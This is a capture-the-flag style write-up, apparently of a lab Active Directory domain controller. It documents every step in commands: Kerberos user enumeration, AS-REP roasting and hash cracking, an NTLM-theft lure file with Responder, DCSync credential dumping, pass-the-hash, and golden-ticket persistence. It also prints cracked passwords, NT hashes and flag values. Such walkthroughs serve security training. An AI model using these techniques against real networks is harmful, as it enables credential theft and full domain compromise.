## Testing

Start: 2026-11-30 12:00

IP:
```IP
10.129.95.180
```
---
ports

```
sudo nmap -p- -Pn -n -vv --min-rate=5000 10.129.95.180 -oA network/nmap_ports
```

![](screenshots/01.png)

DNS, HTTP, Kerberos, RPC, SMB, LDAP, WinRM -> Active Directory Domain Controller

service

```
sudo nmap -p53,80,88,135,139,389,445,464,593,636,3268,3269,5985,9389,49667,49677,49678,49679,49692,49700 -Pn -vv -n --min-rate=5000 -A 10.129.95.180 -oA network/nmap_service
```

![](screenshots/02.png)

HTTP web server: Microsoft IIS 10.0
Domain: `EGOTISTICAL-BANK.LOCAL`
OS (not confirmed): Microsoft Windows 2019 | 10

![](screenshots/03.png)

Hostname: `SAUNA`
Offsync with DC (Update clock for kerberos moves)
SMB Message signing enabled and required (No SMB relay, in hypothetical realistic network)

Add FQDN, Domain, Hostname to `/etc/hosts`

![](screenshots/04.png)


HTTP 80 (Domain, IP ,... resolves to same page)

Browsing: http://sauna.egotistical-bank.local/

![](screenshots/05.png)

No functionality seems interesting

Fuzzing

Vhost

```
ffuf -w /opt/wordlists/SecLists/Discovery/DNS/subdomains-top1million-20000.txt -u http://10.129.95.180 -H "Host: FUZZ.egotistical-bank.local" -fs 32797
```

Nothing

Endpoints

```
ffuf -u http://10.129.95.180/FUZZ -w /opt/wordlists/SecLists/Discovery/Web-Content/raft-small-words.txt
```

Nothing interesting. `images` -> forbidden

No new Technologies 


SMB unauthenticated query

```
nxc smb sauna -u '' -p ''
```

![](screenshots/06.png)

OS: `Windows 10 / Server 2019 Build 17763 x64`
Null auth true

`STATUS_ACCESS_DENIED` to enumerate shares

`guest` account disabled

LDAP

```
nxc ldap sauna -u '' -p ''
```

![](screenshots/07.png)

signing:None, channel binding:No TLS cert (potential LDAP relay in a hypothetical realistic AD network)


Enumerating users via kerberos

Sync with DC

```
sudo ntpdate 10.129.95.180
```

![](screenshots/08.png)

Brute force usernames via Kerberos with kerbrute

```
~/go/bin/kerbrute userenum -vv -d EGOTISTICAL-BANK.LOCAL --dc SAUNA.EGOTISTICAL-BANK.LOCAL /opt/tools/wordlists/SecLists/Usernames/xato-net-10-million-usernames.txt
```

![](screenshots/09.png)

Valid user `hsmith`

![](screenshots/10.png)

`fsmith`

Checking for users with No Pre-auth set

```
impacket-GetNPUsers EGOTISTICAL-BANK.LOCAL/ -usersfile users.txt -dc-ip sauna -format hashcat
```

![](screenshots/11.png)

`fsmith` have `UF_DONT_REQUIRE_PREAUTH` attribute set. Saving AS-REP hash to file (`egotistical-bank.fsmith.AS-REP.hash`)

Trying to crack hash with mode 18200 for AS-REP hash

```
hashcat -m 18200 egotistical-bank.fsmith.AS-REP.hash rockyou.txt
```

![](screenshots/12.png)

Cracked. Plaintext password: `Thestrokes23`

Credential
```
fsmith
```
```
Thestrokes23
```

Validating credential

```
nxc smb sauna -u 'fsmith' -p 'Thestrokes23'
```

![](screenshots/13.png)

Valid credential

SMB shares

```
nxc smb sauna -u 'fsmith' -p 'Thestrokes23' --shares
```

![](screenshots/14.png)

READ to `IPC$`, `netlogon`, `print$`, `SYSVOL`
WRITE to `RICOH Aficio SP 8300DN PCL 6`

Users

```
nxc smb sauna -u 'fsmith' -p 'Thestrokes23' --users
```

![](screenshots/15.png)

New account, service account `svc_loanmgr`

Checking for Kerberoasting

```
impacket-GetUserSPNs -request egotistical-bank.local/fsmith:Thestrokes23 -dc-ip sauna -request-user svc_loanmg
```

No result


Although this requires user interaction, trying to steal a NTLM triggered by account opening malicious file, uploaded in share with WRITE permission

Creating the file with ntlm_theft

```
ntlm_theft -g all -s 10.10.15.221 -f money
```

Using `desktop.ini`

Starting responder 

```
sudo responder -I tun0 -dwv
```

Connecting to writable share

```
smbclient -U fsmith //SAUNA.EGOTISTICAL-BANK.LOCAL/RICOH\ Aficio\ SP\ 8300DN\ PCL\ 6
```

Upload file

```
put desktop.ini
```

![](screenshots/16.png)

Leaving responder in background


Bloodhound enumeration

Using rusthound collector

```
./rusthound-ce -d EGOTISTICAL-BANK.LOCAL -u 'fsmith' -p 'Thestrokes23' -f 10.129.95.180 -z
```

`RustHound-CE Enumeration Completed at 04:13:17 on 11/30/26! Happy Graphing!`

Start BH CE web interface and backend with docker

```
curl -L https://ghst.ly/getbhce -o docker-compose.yml
sudo docker compose up
```

Wait a few seconds to start

(To find password in terminal: Ctrl + Shift + F > "Initial Password")

Browse http://localhost:8080/ui/login and login with `admin:<pass>`

Upload ZIP

Explore > SEARCH > "`fsmith`" > right click object > Add to Owned

Administration > BloodHound Configuration > Analyze Now

Explore > SEARCH > "`fsmith`" > + Member of

No special control, ACEs, ... just discover `fsmith` is a member of RMU

![](screenshots/17.png)

Connecting via WinRM

```
evil-winrm -i sauna -u 'fsmith' -p 'Thestrokes23'
```

```
whoami ; ipconfig
```

![](screenshots/18.png)

Connected as `fsmith` to the target system DC `SAUNA` with IP:  10.129.95.180

User flag

```
type C:\Users\FSmith\Desktop\user.txt
```

![](screenshots/19.png)

user.txt: `661bef1bd09523ff323148a0d3175fde`

No special privileges right away (/priv, /groups)

No new only internal port

Running WinPEAS

Uploading

```
upload winPEAS.ps1
```

Run

```
.\winPEAS.ps1
```

(Additional) Weak password policy

![](screenshots/20.png)

No lockout threshold

![](screenshots/21.png)

In Winlogon Credentials check find potential password for `svc_loanmanager`:
`Moneymakestheworldgoround!`

Autologon is enabled

Checking validity its not valid, but observing account name is different from the one enumerated previously: `svc_loanmgr`. Checking against this account name is valid

```
nxc ldap sauna -u 'svc_loanmgr' -p 'Moneymakestheworldgoround!'
```

![](screenshots/22.png)

Valid

Credential
```
svc_loanmgr
```
```
Moneymakestheworldgoround!
```

Adding account to owned in BH

Explore > SEARCH > "`svc_loanmgr`" > right click object > Add to Owned

Refresh data, analyze

Explore account outbound controls

![](screenshots/23.png)

`svc_loanmgr` has replication rights (DCSync) over the target domain `egotistical-bank.local`  

Performing DCSync as `svc_loanmgr` with impacket secrestsdump

```
impacket-secretsdump EGOTISTICAL-BANK.LOCAL/'svc_loanmgr':'Moneymakestheworldgoround!'@SAUNA.EGOTISTICAL-BANK.LOCAL
```

![](screenshots/24.png)

Recovered all domain accounts NTLM hashes, including privileged accounts `Administrator` and `krbtgt`

```
Administrator:500:aad3b435b51404eeaad3b435b51404ee:823452073d75b9d1cf70ebdf86c7f98e:::

krbtgt:502:aad3b435b51404eeaad3b435b51404ee:4a8899428cad97676ff802229e466e2c:::
```

```
Administrator
```
```NT
823452073d75b9d1cf70ebdf86c7f98e
```

```
krbtgt
```
```NT
4a8899428cad97676ff802229e466e2c
```

(Additional) Domain allows DES encrypted kerberos keys for all accounts domain wide

Connecting as Administrator passing the NT hash via WinRM

```
evil-winrm -i sauna -u 'Administrator' -H '823452073d75b9d1cf70ebdf86c7f98e'
```

Connected. Context and proof

```
whoami ; ipconfig ; type C:\Users\Administrator\Desktop\root.txt
```

![](screenshots/25.png)

Connected as `Adminstrator` (DA) to DC `SAUNA` with IP: 10.129.95.180

root.txt: `d608547a469901b560f3638e73b6f2dd`

End: 2026-11-30 13:50

(Additional) Getting a golden ticket for administrator for persistence simulation using `krbtgt` account privileges

Getting domain SID

```
(Get-ADDomain).DomainSID.Value
```

![](screenshots/26.png)

`S-1-5-21-2966785786-3096785034-1186376766`

Requesting golden ticket

```
impacket-ticketer -nthash 4a8899428cad97676ff802229e466e2c -domain-sid S-1-5-21-2966785786-3096785034-1186376766 -domain EGOTISTICAL-BANK.LOCAL Administrator
```

![](screenshots/27.png)

Edit `/etc/krb5.conf`

```
[libdefaults]
    default_realm = EGOTISTICAL-BANK.LOCAL
    dns_lookup_kdc = false
    dns_lookup_realm = false

[realms]
    EGOTISTICAL-BANK.LOCAL = {
        kdc = SAUNA.EGOTISTICAL-BANK.LOCAL
        admin_server = SAUNA.EGOTISTICAL-BANK.LOCAL
    }

[domain_realm]
    .EGOTISTICAL-BANK.LOCAL = EGOTISTICAL-BANK.LOCAL
    EGOTISTICAL-BANK.LOCAL = EGOTISTICAL-BANK.LOCAL
```

Export ticket

```
export KRB5CCNAME=Administrator.ccache
```

Use with tools, example to connect via WinRM

```
evil-winrm -r EGOTISTICAL-BANK.LOCAL -K Administrator.ccache -i SAUNA.EGOTISTICAL-BANK.LOCAL
```

![](screenshots/28.png)

Connected as `Adminstrator` (DA) to DC `SAUNA` with IP: 10.129.95.180

With this prove that having `krbtgt` account controlled enables persistence as the attacker can forge tickets offline that allow arbitrary identity and group membership, with long lifetime (10 years) and surviving account password resets. This is essentially game over for the domain until `krbtgt` account password is rotated twice, and of course all compromised domain account passwords.

---
#### Post-testing
##### Timeframe
Start: 2026-11-30 12:00

End: 2026-11-30 13:50

Total time: 1h 50min
##### Techniques
- Enumerating domain accounts unauthenticated by brute forcing usernames via kerberos authentication (using kerbrute)
- AS-REP roasting, cracking AS-REP hash recovered due to user account with No Pre-auth enabled (using impacket GetNPUsers)
- Enumerating Privilege Escalation paths with WinPEAS
	- Plaintext credential under Winlogon credentials check 
- DCSync, abusing replication rights -> All domain accounts NTLM
- Post-exploitation & persistance, getting Golden ticket using `krbtgt` account and passing it (PtT) to connect via WinRM
